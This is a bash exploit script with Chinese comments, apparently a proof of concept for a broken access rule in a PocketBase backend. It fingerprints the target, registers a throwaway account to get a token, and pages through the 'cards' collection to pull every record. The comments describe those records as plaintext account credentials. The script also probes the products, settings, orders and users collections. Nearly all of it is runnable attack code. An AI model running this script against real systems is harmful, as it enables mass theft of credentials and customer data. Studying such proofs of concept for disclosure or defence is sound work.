#!/usr/bin/env bash
# PocketBase cards 集合 listRule 仅 @request.target83.example.com != '' → 任意注册用户拖全量凭证库存
# 用法: TARGET=https://www.target59.example.com bash pb_cards_dump.sh
set -u
TARGET="${TARGET:?need TARGET}"
EMAIL="npc$(date +%s)@example.invalid"
PASS="$(openssl rand -hex 8)Aa1!"
UA='Mozilla/5.0'

echo '== [1] 指纹 =='
curl -s --noproxy '*' -A "$UA" "$TARGET/api/health"; echo

echo '== [2] 负控：无 token 读 cards（期望 401）=='
curl -s -o /dev/null -w '%{http_code}\n' --noproxy '*' -A "$UA" \
 "$TARGET/api/collections/cards/records?perPage=1"

echo '== [3] 自助注册拿 token =='
RESP=$(curl -s --noproxy '*' -A "$UA" -X POST "$TARGET/api/collections/users/records" \
 -H 'Content-Type: application/json' \
 -d "{\"email\":\"$EMAIL\",\"password\":\"$PASS\",\"passwordConfirm\":\"$PASS\",\"username\":\"npc$(date +%s)\"}")
echo "$RESP"
TOKEN=$(printf '%s' "$RESP" | python3 -c 'import sys,json;print(json.load(sys.stdin).get("token",""))' 2>/dev/null)
[ -z "$TOKEN" ] && { echo '[!] 注册失败或需邮箱验证，停'; exit 1; }

echo '== [4] 带 token 拖 cards（期望 200 + totalItems 全量）=='
for P in 1 2 3 4 5; do
 curl -s --noproxy '*' -A "$UA" -H "Authorization: $TOKEN" \
 "$TARGET/api/collections/cards/records?perPage=200&page=$P"
 echo
 # 停：解析 totalItems 与已取条数自行判断
done

echo '== [5] 同级集合横向探测（只读）=='
for C in products settings orders users; do
 echo "- $C"
 curl -s --noproxy '*' -A "$UA" -H "Authorization: $TOKEN" \
 "$TARGET/api/collections/$C/records?perPage=1" | head -c 400; echo
done

# 判据:
# 1) /api/health 返回 {"ok":true,...} => PocketBase
# 2) 无 token 401 / 有 token 200 + totalItems 远超本人应有量 => listRule 仅校验登录
# 3) cards.items[*].content 为明文账号/密码 => 兑换凭证库存泄露
# 4) 注册响应 record.verified=true => 无邮箱验证，注册即可用于拖库
# 取证: 保存每页原始 JSON、状态码、测试账号 email（口令脱敏）
